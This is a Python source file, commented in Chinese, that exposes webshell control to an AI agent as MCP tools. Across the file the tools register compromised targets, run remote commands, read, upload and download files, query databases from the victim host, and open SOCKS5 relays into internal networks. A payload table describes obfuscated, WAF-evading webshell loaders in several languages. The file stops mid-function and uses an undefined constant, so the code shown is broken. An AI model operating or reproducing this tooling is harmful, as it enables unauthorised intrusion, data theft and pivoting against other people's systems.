"""WebShell 工具族（原 MoreLian 能力，合并进 EasyShell MCP）。

设计原则：**工具少、能力全**。

- 精选 18 个高频工具覆盖日常（目标管理 / 会话 / 执行 / 文件 / 数据库 / 代理 / 插件 / 载荷 / 设置）；
- 再加一个通用逃生口 `webshell_rpc(method, args)`，引擎白名单里的 178 个方法全部可达；
- 不做 1:1 映射，也不在每次调用里新建连接/重新登录（连接与会话都在 `webshell_api.WebShellAPI` 里复用）。

所有工具都遵守三条：
  1. 一次工具调用只发一次 HTTP（`rpc` 内部仅 401 与「会话失效」会重放一次）；
  2. 长任务（上传/下载/扫描/终端）都有明确的片大小、片数与总字节上限；
  3. 报错串带 method + HTTP 状态 + 后端 error 原文，便于直接定位。
"""

from __future__ import annotations

import base64
import json
import socket
import time
from pathlib import Path
from typing import Any, Optional

from webshell_api import (
    WebShellAPI,
    WebShellError,
    WebShellMethodError,
    client_from_env,
)

# 模块用到的全部 RPC 方法（测试会校验：这里 ⊆ Go 白名单，且 AST 扫出来的调用点 ⊆ 这里）。
RPC_METHODS_USED: tuple[str, ...] = (
    "ListShellsPage",
    "GetShell",
    "SaveShell",
    "DeleteShell",
    "TestShellConnection",
    "ConnectSim",
    "CloseSim",
    "SimPing",
    "SimBigFileSupports",
    "SimExec",
    "TerminalExec",
    "SimListDirPage",
    "SimReadFile",
    "SimReadFileBase64",
    "SimUploadBinaryBase64",
    "SimBigFileUploadBase64",
    "SimBigFileSize",
    "SimBigFileDownloadRange",
    "SimSaveRemoteFileLocallyChunked",
    "DatabaseQueryDirect",
    "DefaultDBPort",
    "StartSocksRelayProxy",
    "StopSocksRelayProxy",
    "GetSocksRelayStatus",
    "GetHttpRelayStatus",
    "SimPortScan",
    "SimProcessList",
    "SimListServices",
    "SimWebShellScan",
    "SimJavaScreenPNGBase64",
    "SimGetTargetRuntimeInfo",
    "SimListWindowsDrives",
    "SimGetExecPanelContext",
    "JavaPluginInvoke",
    "PayloadLoaderDownloadFromForm",
    "GeneratePayloadLoaderByForm",
    # 脚本类型 / 加密器枚举（webshell_list_payloads：生成脚本前先查清单）
    "GetPayloadNames",
    "GetCryptionNames",
    "ListAllSettings",
    "GetSetting",
    "SetSetting",
    "ProgramDefaultReqWrap",
    "ListBuiltinUserAgents",
)

# 上传：单片 512KB（base64 后约 683KB，远低于服务端 64MB 体上限），总量 32MB。
DEFAULT_UPLOAD_CHUNK = 512 * 1024
MAX_UPLOAD_CHUNK = 4 * 1024 * 1024
MAX_UPLOAD_BYTES = 32 * 1024 * 1024
UPLOAD_CHUNK_TIMEOUT = 120.0

# 下载：单片 1MB，总量 64MB（超过就走控制台侧落盘）。
DEFAULT_DOWNLOAD_CHUNK = 1024 * 1024
MAX_DOWNLOAD_BYTES = 64 * 1024 * 1024
DOWNLOAD_CHUNK_TIMEOUT = 180.0

# 报告/输出上限，避免一次 tool 结果把模型上下文撑爆。
MAX_TEXT_OUTPUT = 16000

# 插件分发：插件名 → (RPC 方法, 位置字段, 字段类型)。parameters 为 JSON 对象或空格/逗号分隔。
_PLUGIN_SPECS: dict[str, dict[str, Any]] = {
    "portscan": {"method": "SimPortScan", "fields": ("hosts", "ports", "timeout_ms"), "types": (str, str, int)},
    "process": {"method": "SimProcessList", "fields": ("keyword",), "types": (str,)},
    "services": {"method": "SimListServices", "fields": (), "types": ()},
    "webscan": {"method": "SimWebShellScan", "fields": ("path",), "types": (str,)},
    "screen": {"method": "SimJavaScreenPNGBase64", "fields": (), "types": ()},
    "runtime": {"method": "SimGetTargetRuntimeInfo", "fields": (), "types": ()},
    "drives": {"method": "SimListWindowsDrives", "fields": (), "types": ()},
    "exec_panel": {"method": "SimGetExecPanelContext", "fields": (), "types": ()},
    "java_plugin": {
        "method": "JavaPluginInvoke",
        "fields": ("jar_b64", "class_name", "method_name", "arg"),
        "types": (str, str, str, str),
    },
}

_api: Optional[WebShellAPI] = None
_api_factory = None


def _get_api() -> WebShellAPI:
    global _api
    if _api is None:
        _api = _api_factory() if _api_factory is not None else client_from_env()
    return _api


def _truncate(text: str, limit: int = MAX_TEXT_OUTPUT) -> str:
    if len(text) <= limit:
        return text
    return text[:limit] + f"\n...（已截断，共 {len(text)} 字符；可用更小的范围重取）"


def _brief(value: Any, limit: int = 80) -> str:
    text = str(value if value is not None else "").replace("\n", " ")
    return text if len(text) <= limit else text[: limit - 1] + "…"


def _human_size(size: Any) -> str:
    try:
        n = float(size)
    except (TypeError, ValueError):
        return str(size)
    for unit in ("B", "KB", "MB", "GB"):
        if n < 1024 or unit == "GB":
            return f"{n:.0f}{unit}" if unit == "B" else f"{n:.1f}{unit}"
        n /= 1024
    return f"{n:.1f}GB"


# Node.js 载荷（引擎 NodeDynamicPayload）：产物是单文件 .js，默认加密器 NODE_AES_BASE64。
# 这里只补默认值并原样透传 payload 名，不对其它载荷做任何改写（PHP/Java/ASP 行为不变）。
NODE_PAYLOAD_NAME = "NodeDynamicPayload"
NODE_DEFAULT_CRYPTION = "NODE_AES_BASE64"

# 脚本类型（payload）对照表：给「写清楚」用的人读信息。
#
# 引擎是唯一权威（GetPayloadNames / GetCryptionNames）；这里只补「引擎不返回、但选型时必须知道」
# 的三件事：落地产物是什么语言 / 文件扩展名是什么 / 密钥(secretKey) 与专属参数有什么要求。
# 扩展名取自服务端真实的生成分支（protocol.GenerateGodzillaLoader 的返回 ext）。
PAYLOAD_META: dict[str, dict[str, str]] = {
    "PhpDynamicPayload": {
        "lang": "PHP",
        "ext": ".php",
        "secret_key": "必填；仅 PHP_EVAL_XOR_BASE64 可省（用默认 key，免密钥小马）",
        "extra": "loader_profile=compact 可出小体积/WAF 友好版（compact 不支持 C2 Profile）",
        "encoding": "UTF-8 / GBK",
        "note": "Godzilla 语义：小马 stub 首连注入 payload，扩展能力走插件",
    },
    "AspDynamicPayload": {
        "lang": "ASP(VBS)",
        "ext": ".asp",
        "secret_key": "必填",
        "extra": "",
        "encoding": "UTF-8 / GBK",
        "note": "ASP_EVAL_BASE64 为 eval 族单文件形态",
    },
    "JavaDynamicPayload": {
        "lang": "Java(JSP)",
        "ext": ".jsp / .jspx",
        "secret_key": "必填",
        "extra": (
            "jsp_loader_suffix=jsp|jspx（决定落 .jsp 还是 .jspx）；"
            "jsp_ws_namespace=javax(Tomcat 9-)|jakarta(Tomcat 10+)；"
            "jsp_obfuscation=off|unicode|decimal|hex|xml|random|double（后四者仅 jspx）"
        ),
        "encoding": "UTF-8 / GBK",
        "note": "直写加载器形态（落 payload.class + Class.forName），jsp/jspx 都覆盖",
    },
    "CShapDynamicPayload": {
        "lang": "C#(.NET)",
        "ext": ".aspx / .ashx / .asmx",
        "secret_key": "必填",
        "extra": "落地形态由加密器决定：ASMX_* → .asmx（要 SOAP handler）；*_ASHX → .ashx（generic handler）；其余 → .aspx",
        "encoding": "UTF-8 / GBK",
        "note": "ASP.NET 站点需启用对应 handler，否则刚落地就 404/500",
    },
    "NodeDynamicPayload": {
        "lang": "Node.js",
        "ext": ".js",
        "secret_key": "必填",
        "extra": "完整脚本（不是 stub+首连注入）；节点上 `node shell.js 41888` 起服务后目标 URL 指向该端口",
        "encoding": "UTF-8",
        "note": "加密器只有 AES/XOR 两族（没有 raw/图片族）",
    },
}

# 引擎不可用时的兜底矩阵（与 registry.cryptionByPayload 对齐，只用于展示，不参与生成）。
_PAYLOAD_CRYPTIONS_FALLBACK: dict[str, tuple[str, ...]] = {
    "PhpDynamicPayload": ("PHP_XOR_BASE64", "PHP_XOR_RAW", "PHP_EVAL_XOR_BASE64", "PHP_AES_XOR_BASE64"),
    "AspDynamicPayload": ("ASP_XOR_BASE64", "ASP_BASE64", "ASP_XOR_RAW", "ASP_RAW", "ASP_EVAL_BASE64"),
    "JavaDynamicPayload": ("JAVA_AES_BASE64", "JAVA_AES_BASE64Ex", "JAVA_AES_RAW", "JAVA_GZIP", "JAVA_XOR_IMAGE"),
    "CShapDynamicPayload": (
        "CSHAP_AES_BASE64", "CSHAP_AES_BASE64Ex", "CSHAP_AES_RAW", "CSHAP_GZIP", "CSHAP_XOR_IMAGE",
        "CSHAP_ASMX_AES_BASE64", "CSHAP_ASMX_AES_BASE64Ex", "CSHAP_ASMX_XOR_IMAGE",
        "CSHAP_AES_BASE64_ASHX", "CSHAP_AES_RAW_ASHX", "CSHAP_GZIP_ASHX", "CSHAP_XOR_IMAGE_ASHX",
        "CSHAP_EVAL_AES_BASE64", "CSHAP_EVAL_AES_BASE64_ASHX",
    ),
    "NodeDynamicPayload": ("NODE_AES_BASE64", "NODE_XOR_BASE64"),
}


def _is_node_payload(payload: Any) -> bool:
    """载荷名是否属于 Node 族（大小写不敏感；兼容 'node' 简写）。"""
    return "node" in str(payload or "").strip().lower()


def _apply_payload_defaults(form: dict[str, Any]) -> dict[str, Any]:
    """按载荷补全缺省字段：Node 未填加密器时用 NODE_AES_BASE64；其它载荷原样返回。"""
    out = dict(form)
    if _is_node_payload(out.get("payload")) and not str(out.get("cryption") or "").strip():
        out["cryption"] = NODE_DEFAULT_CRYPTION
    return out


def _pick_free_port() -> int:
    with socket.socket(socket.AF_INET, socket.SOCK_STREAM) as s:
        s.bind(("127.0.0.1", 0))
        return int(s.getsockname()[1])


def _as_dict(value: Any) -> dict:
    return value if isinstance(value, dict) else {}


def _as_list(value: Any) -> list:
    """引擎返回可能是 list、包一层的 dict、或 JSON 字符串，统一取成 list。"""
    if isinstance(value, list):
        return value
    if isinstance(value, dict):
        for key in ("items", "list", "data", "result", "names"):
            inner = value.get(key)
            if isinstance(inner, list):
                return inner
        return []
    if isinstance(value, str):
        try:
            return _as_list(json.loads(value))
        except ValueError:
            return []
    return []



def _parse_plugin_params(spec: dict, params: str) -> list:
    """把 params 解析成位置参数：JSON 对象优先，其次按 fields 顺序切分。"""
    fields: tuple[str, ...] = spec["fields"]
    types: tuple[Any, ...] = spec["types"]
    text = (params or "").strip()
    data: Any = None
    if text.startswith("{"):
        data = json.loads(text)
    elif text:
        parts = [p for p in text.replace(",", " ").split() if p]
        data = dict(zip(fields, parts))
    if not isinstance(data, dict):
        data = {}

    out: list = []
    for name, typ in zip(fields, types):
        raw = data.get(name, "" if typ is str else 0)
        if typ is int:
            try:
                out.append(int(raw or 0))
            except (TypeError, ValueError):
                raise WebShellError(f"参数 {name} 需要整数，收到 {raw!r}")
        else:
            out.append("" if raw is None else str(raw))
    return out


def register_webshell_tools(mcp, *, api_factory=None) -> None:
    """把 WebShell 工具注册到已有的 FastMCP 实例（与 easyshell_* 同一套 server）。"""
    global _api_factory
    if api_factory is not None:
        _api_factory = api_factory

    # ------------------------------------------------------------------ 目标

    @mcp.tool()
    async def webshell_list_targets(group: str = "", page: int = 1, page_size: int = 50) -> str:
        """列出 WebShell 目标（RPC: ListShellsPage(groupID, page, pageSize)）。

        Args:
            group: 分组 id，空=全部（分组 id 见 webshell_rpc('ListGroups')）
            page: 页码，从 1 开始
            page_size: 每页条数（1~200，超过按 200 截）

        Returns:
            目标列表文本：目标 id / 备注 / 载荷 / 加密器 / URL / 更新时间。
        """
        api = _get_api()
        try:
            res = _as_dict(await api.rpc(
                "ListShellsPage", (group or "").strip(), max(1, int(page)), max(1, min(int(page_size), 200))
            ))
        except WebShellError as exc:
            return f"查询失败: {exc}"

        entries = res.get("entries") or []
        total = res.get("total", len(entries))
        if not entries:
            return f"没有匹配的目标（group={group or '全部'}, page={page}, total={total}）"
        lines = [f"目标 {len(entries)} 条（total={total}）", "目标id | 备注 | 载荷 | 加密器 | URL | 更新时间", "-" * 110]
        for e in entries:
            e = _as_dict(e)
            lines.append(
                "  %-12s | %-14s | %-20s | %-10s | %-40s | %s"
                % (
                    _brief(e.get("id"), 12),
                    _brief(e.get("remark"), 14),
                    _brief(e.get("payload"), 20),
                    _brief(e.get("cryption"), 10),
                    _brief(e.get("url"), 40),
                    _brief(e.get("updateTime"), 19),
                )
            )
        lines.append("\n下一步: webshell_connect('<目标id>')，或直接把目标 id 传给 webshell_exec 自动建会话")
        return _truncate("\n".join(lines))

    @mcp.tool()
    async def webshell_add_target(form: dict) -> str:
        """登记一条 WebShell 目标（RPC: SaveShell(ShellForm)）。

        必填四件套就是「地址 + 口令 + 脚本类型 + 加密器」：
            url      目标 shell 的完整 URL（含协议；服务端按扩展名嗅探协议族）
            password 连接密码
            payload  脚本类型，取值见 `webshell_list_payloads()`
            cryption 加密器/协议，必须属于该 payload（同样见 `webshell_list_payloads()`）

        Args:
            form: 目标表单字典。
                必填：url / password / payload / cryption
                连接相关：secretKey、encoding（UTF-8|GBK）、connTimeout、readTimeout、
                    proxyType/proxyHost/proxyPort
                请求伪装：headers、reqLeft、reqRight、reqLRMode、headerGateName/headerGateValue
                生成/形态相关：jspLoaderSuffix（jsp|jspx）、jspWsNamespace（javax|jakarta）、
                    jspObfuscation、loaderProfile（compact）、c2Profile
                管理相关：remark、note、groupId；`id` 留空=新建
                示例（PHP）：{"url":"http://target/shell.php","password":"p","secretKey":"k",
                    "payload":"PhpDynamicPayload","cryption":"PHP_XOR_BASE64"}
                示例（Node）：{"url":"http://127.0.0.1:41888/","password":"p","secretKey":"k",
                    "payload":"NodeDynamicPayload","cryption":"NODE_AES_BASE64"}（cryption 可省，自动补 AES）

        Returns:
            新建目标的 id，以及立即可用的连通性测试命令。
        """
        api = _get_api()
        if not isinstance(form, dict) or not form:
            return "form 不能为空（至少要有 url / password / payload / cryption）"
        payload = _apply_payload_defaults(form)
        payload["id"] = str(payload.get("id") or "")
        try:
            new_id = await api.rpc("SaveShell", payload)
        except WebShellError as exc:
            return f"保存失败: {exc}"
        return f"已保存目标: {new_id}\n提示: webshell_test_target('{new_id}') 可立即验证连通性"

    @mcp.tool()
    async def webshell_update_target(shell_id: str, form: dict) -> str:
        """更新已有目标（RPC: GetShell 合并 + SaveShell；未提供的字段保持不变）。

        Args:
            shell_id: 目标 id（webshell_list_targets 里的「目标id」）
            form: 要覆盖的字段（键名同 webshell_add_target 的 form）

        Returns:
            更新结果与目标 id。
        """
        api = _get_api()
        shell_id = (shell_id or "").strip()
        if not shell_id:
            return "shell_id 不能为空"
        if not isinstance(form, dict) or not form:
            return "form 不能为空（至少给一个要改的字段）"
        try:
            current = _as_dict(await api.rpc("GetShell", shell_id))
        except WebShellError as exc:
            return f"读取目标失败: {exc}"
        if not current:
            return f"目标不存在: {shell_id}"
        merged = {k: v for k, v in current.items() if v not in (None, "")}
        merged.update(form)
        merged["id"] = shell_id
        merged = _apply_payload_defaults(merged)
        try:
            await api.rpc("SaveShell", merged)
        except WebShellError as exc:
            return f"更新失败: {exc}"
        return f"已更新目标 {shell_id}（字段: {', '.join(sorted(form.keys()))}）"

    @mcp.tool()
    async def webshell_delete_target(shell_id: str) -> str:
        """删除目标（RPC: DeleteShell(shellID)），同时吊销其运行时会话与隧道。

        Args:
            shell_id: 目标 id

        Returns:
            删除结果。
        """
        api = _get_api()
        key = (shell_id or "").strip()
        if not key:
            return "shell_id 不能为空"
        try:
            await api.rpc("DeleteShell", key)
        except WebShellError as exc:
            return f"删除失败: {exc}"
        api.forget_shell(key)
        return f"已删除目标 {key}"

    @mcp.tool()
    async def webshell_test_target(session_id: str) -> str:
        """连通性检测（已有会话 → SimPing，1 次往返；否则 TestShellConnection 完整握手）。

        Args:
            session_id: 目标 id 或会话 id

        Returns:
            连通结果；失败时给出后端 error 原文。
        """
        api = _get_api()
        key = (session_id or "").strip()
        if not key:
            return "session_id 不能为空"
        try:
            shell_id = await api.shell_id_of(key)
            cached = api.session_for_shell(shell_id)
            if cached and await api.session_alive(cached):
                await api.rpc("SimPing", cached)
                return f"连接正常: {shell_id}（复用会话 {cached}，SimPing 1 次往返）"
            await api.rpc("TestShellConnection", shell_id)
        except WebShellError as exc:
            return f"测试失败: {exc}"
        return f"连接正常: {shell_id}（协议握手成功）"

    # ------------------------------------------------------------------ 会话

    @mcp.tool()
    async def webshell_connect(shell_id: str, force: bool = False) -> str:
        """为目标建立协议会话（RPC: ConnectSim(shellID) → {sessionId, waf}）。

        Args:
            shell_id: 目标 id
            force: True=强制新建会话（会回收该目标已有的会话/隧道/终端）；默认复用仍有效的会话

        Returns:
            目标 id、会话 id，以及是否复用了旧会话。
        """
        api = _get_api()
        key = (shell_id or "").strip()
        if not key:
            return "shell_id 不能为空"
        before = api.session_for_shell(key)
        try:
            session_id = await api.connect(key, force=bool(force))
        except WebShellError as exc:
            return f"连接失败: {exc}"
        reused = bool(before) and before == session_id
        return (
            f"{'会话已复用' if reused else '会话已建立'}\n"
            f"  目标 id: {key}\n  会话 id: {session_id}\n"
            f"  已缓存会话数: {api.session_count()}"
        )

    @mcp.tool()
    async def webshell_disconnect(session_id: str) -> str:
        """关闭会话（RPC: CloseSim(sessionID)），同时回收该会话的 SOCKS5/HTTP 中继与伪终端。

        Args:
            session_id: 会话 id 或目标 id

        Returns:
            关闭结果。
        """
        api = _get_api()
        key = (session_id or "").strip()
        if not key:
            return "session_id 不能为空"
        try:
            await api.close_session(key)
        except WebShellError as exc:
            return f"关闭失败: {exc}"
        return f"已关闭会话 {key}"

    # ------------------------------------------------------------------ 执行

    @mcp.tool()
    async def webshell_exec(
        session_id: str,
        command: str,
        terminal: bool = False,
        terminal_type: str = "realcmd",
        timeout: int = 60,
    ) -> str:
        """在目标上执行命令（RPC: SimExec 或 TerminalExec）。

        Args:
            session_id: 目标 id 或会话 id（传目标 id 会自动建会话）
            command: 命令。Windows 合并多条用 `cmd /c "a&b"`，Linux 用 `;`
            terminal: True=走伪终端（保留 cd 等上下文，TerminalExec）；False=一次性执行（SimExec）
            terminal_type: terminal=True 时生效，realcmd | superterminal
            timeout: 本工具等待 RPC 返回的秒数（1~600）

        Returns:
            退出码与 stdout/stderr（超长会截断）。
        """
        api = _get_api()
        if not (command or "").strip():
            return "command 不能为空"
        tmo = float(max(1, min(int(timeout or 60), 600)))
        try:
            if terminal:
                res = _as_dict(await api.call_session(
                    "TerminalExec", session_id, (terminal_type or "realcmd").strip(), command, timeout=tmo
                ))
                body = res.get("output") or "(无输出)"
                lines = [f"[{res.get('terminalType') or terminal_type}] {command}", f"退出码: {res.get('exitCode', 0)}"]
                if res.get("workingDir"):
                    lines.append(f"当前目录: {res.get('workingDir')}")
                lines += ["--- 输出 ---", str(body)]
                return _truncate("\n".join(lines))

            res = _as_dict(await api.call_session("SimExec", session_id, command, timeout=tmo))
        except WebShellError as exc:
            return f"执行失败: {exc}"

        body = str(res.get("stdout") or "")
        stderr = str(res.get("stderr") or "")
        if stderr:
            body += ("\n" if body else "") + "[stderr]\n" + stderr
        lines = [
            f"命令: {command}",
            f"成功: {res.get('ok')}  exitCode: {res.get('exitCode', 0)}"
            + (f"  拦截: {res.get('blockedBy')}" if res.get("blockedBy") else ""),
            "--- 输出 ---",
            body if body.strip() else "(无输出)",
        ]
        return _truncate("\n".join(lines))

    # ------------------------------------------------------------------ 文件

    @mcp.tool()
    async def webshell_list_dir(session_id: str, path: str, page: int = 1, page_size: int = 200) -> str:
        """列目录（RPC: SimListDirPage(sessionID, dir, page, pageSize)）。

        Args:
            session_id: 目标 id 或会话 id
            path: 目录路径；Windows 用正斜杠（C:/Windows），*nix 用 /etc
            page: 页码，从 1 开始
            page_size: 每页条数（1~1000）

        Returns:
            目录条目（D=目录 F=文件 d?=目录无权限读取）与总数。
        """
        api = _get_api()
        try:
            res = _as_dict(await api.call_session(
                "SimListDirPage", session_id, path, max(1, int(page)), max(1, min(int(page_size), 1000))
            ))
        except WebShellError as exc:
            return f"列目录失败: {exc}"
        entries = res.get("entries") or []
        total = res.get("total", len(entries))
        if not entries:
            return f"{path} 无内容（total={total}）"
        lines = [f"{path} 共 {total} 项（本页 {len(entries)}）", "类型 | 大小 | 名称", "-" * 90]
        for e in entries:
            e = _as_dict(e)
            mark = "d?" if e.get("noAccess") else ("D" if e.get("isDir") else "F")
            size = "" if e.get("isDir") else _human_size(e.get("size", 0))
            lines.append("  %-2s | %8s | %s" % (mark, size, _brief(e.get("name"), 80)))
        return _truncate("\n".join(lines))

    @mcp.tool()
    async def webshell_read_file(
        session_id: str, path: str, as_base64: bool = False, max_chars: int = 12000
    ) -> str:
        """读远端文件（RPC: SimReadFile / SimReadFileBase64）。

        Args:
            session_id: 目标 id 或会话 id
            path: 完整路径
            as_base64: True=按 Base64 读（二进制安全）；False=按文本读
            max_chars: 返回给模型的字符上限（512~40000）

        Returns:
            文件内容（超限截断并注明原始长度）。
        """
        api = _get_api()
        limit = max(512, min(int(max_chars or 12000), 40000))
        try:
            if as_base64:
                text = str(await api.call_session("SimReadFileBase64", session_id, path) or "")
                head = f"{path} 的 Base64（{len(text)} 字符 ≈ {len(text) * 3 // 4} 字节）:"
            else:
                text = await api.call_session("SimReadFile", session_id, path)
                text = text if isinstance(text, str) else json.dumps(text, ensure_ascii=False)
                head = f"{path}（{len(text)} 字符）"
        except WebShellError as exc:
            return f"读取失败: {exc}"
        return _truncate(f"{head}\n--- 内容 ---\n{text}", limit)

    @mcp.tool()
    async def webshell_upload_file(
        session_id: str,
        remote_path: str,
        content_base64: str = "",
        local_path: str = "",
        chunk_size: int = DEFAULT_UPLOAD_CHUNK,
    ) -> str:
        """上传文件到目标（RPC: 小文件 SimUploadBinaryBase64；大文件分片 SimBigFileUploadBase64）。

        Args:
            session_id: 目标 id 或会话 id
            remote_path: 目标上的完整路径（含文件名）
            content_base64: 内容 Base64（与 local_path 二选一，同时给时以它为准）
            local_path: **MCP 本机**的文件路径（不是控制台机器）
            chunk_size: 分片字节数（64KB~4MB，默认 512KB）；文件大于它时自动分片

        Returns:
            目标路径、字节数与分片数；分片上传后会用 SimBigFileSize 复核大小。
        """
        api = _get_api()
        target = (remote_path or "").strip()
        if not target:
            return "remote_path 不能为空"
        chunk = max(64 * 1024, min(int(chunk_size or DEFAULT_UPLOAD_CHUNK), MAX_UPLOAD_CHUNK))
        try:
            if (content_base64 or "").strip():
                raw = base64.b64decode(content_base64.strip(), validate=True)
                source = "content_base64"
            elif (local_path or "").strip():
                local = Path(local_path).expanduser()
                if not local.is_file():
                    return f"本机文件不存在: {local}"
                raw = local.read_bytes()
                source = str(local)
            else:
                return "content_base64 与 local_path 至少要给一个"
        except (ValueError, OSError) as exc:
            return f"读取上传内容失败: {exc}"

        if len(raw) > MAX_UPLOAD_BYTES:
            return (
                f"文件过大: {_human_size(len(raw))} > 上限 {_human_size(MAX_UPLOAD_BYTES)}。"
                "请先切分，或用 webshell_rpc('SimUploadLocalFileChunked', ...) 让控制台侧直接推文件"
            )

        try:
            session = await api.resolve_session(session_id)
            if len(raw) <= chunk:
                await api.rpc("SimUploadBinaryBase64", session, target, base64.b64encode(raw).decode("ascii"))
                chunks = 1
            else:
                chunks = 0
                for offset in range(0, len(raw), chunk):
                    part = raw[offset: offset + chunk]
                    await api.rpc(
                        "SimBigFileUploadBase64",
                        session,
                        target,
                        offset,
                        base64.b64encode(part).decode("ascii"),
                        timeout=UPLOAD_CHUNK_TIMEOUT,
                    )
                    chunks += 1
            remote_size: Any = "?"
            try:
                remote_size = await api.rpc("SimBigFileSize", session, target)
            except WebShellError:
                pass
        except WebShellError as exc:
            return f"上传失败: {exc}"

        ok = str(remote_size) == str(len(raw))
        return (
            f"已上传 {_human_size(len(raw))} → {target}\n"
            f"  来源: {source}\n  分片: {chunks} × {_human_size(chunk)}\n"
            f"  目标侧大小: {remote_size}{'' if ok else '（与本地不一致，请抽查文件）'}"
        )

    @mcp.tool()
    async def webshell_download_file(
        session_id: str,
        remote_path: str,
        local_path: str = "",
        pull_to_mcp: bool = False,
        chunk_size: int = DEFAULT_DOWNLOAD_CHUNK,
        max_bytes: int = 16 * 1024 * 1024,
    ) -> str:
        """下载目标文件（RPC: SimSaveRemoteFileLocallyChunked 或分片 SimBigFileDownloadRange）。

        Args:
            session_id: 目标 id 或会话 id
            remote_path: 目标上的完整路径
            local_path: 落盘路径。pull_to_mcp=False 时是**控制台机器**的路径（空=临时目录）；
                pull_to_mcp=True 时是**MCP 本机**路径（空=webshell_downloads/<文件名>）
            pull_to_mcp: True=把字节分片拉回 MCP 本机（受 max_bytes 限制）；False=让控制台侧直接落盘（大文件首选）
            chunk_size: 分片字节数（64KB~4MB）
            max_bytes: pull_to_mcp=True 时的字节上限（最大 64MB）

        Returns:
            落盘路径与实际字节数。
        """
        api = _get_api()
        remote = (remote_path or "").strip()
        if not remote:
            return "remote_path 不能为空"
        chunk = max(64 * 1024, min(int(chunk_size or DEFAULT_DOWNLOAD_CHUNK), MAX_DOWNLOAD_CHUNK))
        cap = max(1, min(int(max_bytes or MAX_DOWNLOAD_BYTES), MAX_DOWNLOAD_BYTES))
        try:
            session = await api.resolve_session(session_id)
            if not pull_to_mcp:
                saved = await api.rpc(
                    "SimSaveRemoteFileLocallyChunked",
                    session,
                    remote,
                    (local_path or "").strip(),
                    0,
                    timeout=1800.0,
                )
                return (
                    f"下载完成（控制台侧落盘）\n  目标侧: {remote}\n  控制台侧: {saved}\n"
                    "  提示: 该路径在 EasyShell 控制台所在机器；要拉回 MCP 本机请用 pull_to_mcp=True"
                )

            total = int(await api.rpc("SimBigFileSize", session, remote) or 0)
            if total <= 0:
                return f"目标文件大小读取失败（{remote}），无法分片下载"
            want = min(total, cap)
            buf = bytearray()
            offset = 0
            while offset < want:
                length = min(chunk, want - offset)
                b64 = await api.rpc(
                    "SimBigFileDownloadRange", session, remote, offset, length, timeout=DOWNLOAD_CHUNK_TIMEOUT
                )
                part = base64.b64decode(str(b64 or ""))
                if not part:
                    break
                buf += part
                offset += len(part)
                if len(buf) > MAX_DOWNLOAD_BYTES:
                    return f"下载中断：已取 {_human_size(len(buf))}，超过上限 {_human_size(MAX_DOWNLOAD_BYTES)}"
        except (WebShellError, ValueError) as exc:
            return f"下载失败: {exc}"

        dest = Path(local_path).expanduser() if (local_path or "").strip() else (
            Path.cwd() / "webshell_downloads" / Path(remote).name
        )
        try:
            dest.parent.mkdir(parents=True, exist_ok=True)
            dest.write_bytes(bytes(buf))
        except OSError as exc:
            return f"写入本机失败: {exc}"
        note = "" if len(buf) >= total else f"（已按上限截取，目标实际 {_human_size(total)}）"
        return f"下载完成（拉回 MCP 本机）\n  目标侧: {remote}\n  本机: {dest}\n  字节: {len(buf)}{note}"

    # ------------------------------------------------------------------ 数据库

    @mcp.tool()
    async def webshell_db_query(
        session_id: str,
        db_type: str,
        host: str,
        query: str,
        user: str = "",
        password: str = "",
        database: str = "",
        charset: str = "",
        port: int = 0,
    ) -> str:
        """在目标侧执行 SQL（RPC: DatabaseQueryDirect(sessionID, dbType, host, port, user, password, database, charset, query)）。

        连库动作发生在目标机器上（目标需要能连通该数据库）。

        Args:
            session_id: 目标 id 或会话 id
            db_type: mysql / mssql / postgres / oracle / sqlite 等（见 webshell_rpc('ListSupportedDBTypes')）
            host: 数据库地址
            query: SQL 语句
            user / password / database / charset: 连接参数
            port: 端口；0 = 用引擎默认端口（DefaultDBPort）

        Returns:
            SQL 文本结果（超长截断）。
        """
        api = _get_api()
        if not (query or "").strip():
            return "query 不能为空"
        real_port = int(port or 0)
        try:
            session = await api.resolve_session(session_id)
            if real_port <= 0:
                try:
                    real_port = int(await api.rpc("DefaultDBPort", (db_type or "").strip()) or 0)
                except (WebShellError, TypeError, ValueError):
                    real_port = 0
            text = await api.rpc(
                "DatabaseQueryDirect",
                session,
                (db_type or "").strip(),
                (host or "").strip(),
                real_port,
                user or "",
                password or "",
                database or "",
                charset or "",
                query,
                timeout=600.0,
            )
        except WebShellError as exc:
            return f"查询失败: {exc}"
        out = text if isinstance(text, str) else json.dumps(text, ensure_ascii=False)
        return _truncate(
            f"{db_type}@{host}:{real_port}/{database}\nSQL: {_brief(query, 300)}\n--- 结果 ---\n{out}"
        )

    # ------------------------------------------------------------------ 代理

    @mcp.tool()
    async def webshell_start_socks(session_id: str, port: int = 0, dial_timeout_ms: int = 10000) -> str:
        """建立 SOCKS5 中继（RPC: StartSocksRelayProxy(sessionID, bindHost, bindPort, dialTimeoutMs)）。

        监听端在**EasyShell 控制台本机**，出口 IP 是目标。仅 PHP 会话支持会话代理中继。

        Args:
            session_id: 目标 id 或会话 id
            port: 控制台侧监听端口；0 = 自动挑一个空闲端口（引擎不接受 0）
            dial_timeout_ms: 目标侧拨号超时毫秒（<=0 用 10000）

        Returns:
            监听地址与 curl 用法。
        """
        api = _get_api()
        bind_port = int(port) if int(port or 0) > 0 else _pick_free_port()
        try:
            addr = await api.call_session(
                "StartSocksRelayProxy", session_id, "127.0.0.1", bind_port, int(dial_timeout_ms) or 10000
            )
        except WebShellError as exc:
            return f"启动失败: {exc}"
        return (
            "SOCKS5 中继已启动\n"
            f"  监听: {addr or f'127.0.0.1:{bind_port}'}（EasyShell 控制台本机）\n"
            f"  用法: curl --socks5 127.0.0.1:{bind_port} http://<内网目标>/"
        )

    @mcp.tool()
    async def webshell_stop_socks(session_id: str) -> str:
        """停止 SOCKS5 中继（RPC: StopSocksRelayProxy(sessionID)）。

        Args:
            session_id: 目标 id 或会话 id

        Returns:
            停止结果。
        """
        api = _get_api()
        try:
            await api.call_session("StopSocksRelayProxy", session_id)
        except WebShellError as exc:
            return f"停止失败: {exc}"
        return f"已停止 SOCKS5 中继（session={session_id}）"

    @mcp.tool()
    async def webshell_list_proxies(session_id: str = "") -> str:
        """查看中继状态（RPC: GetSocksRelayStatus / GetHttpRelayStatus）。

        Args:
            session_id: 目标 id 或会话 id；留空则遍历本进程已缓存的会话（引擎不支持「列出全部」）

        Returns:
            SOCKS5 与 HTTP 中继的运行状态、监听地址、连接数，以及**用途/备注**
            （引擎没给用途时显示「未填写」；主机隧道请用 easyshell_list_tunnels 看 Remark）。
        """
        api = _get_api()
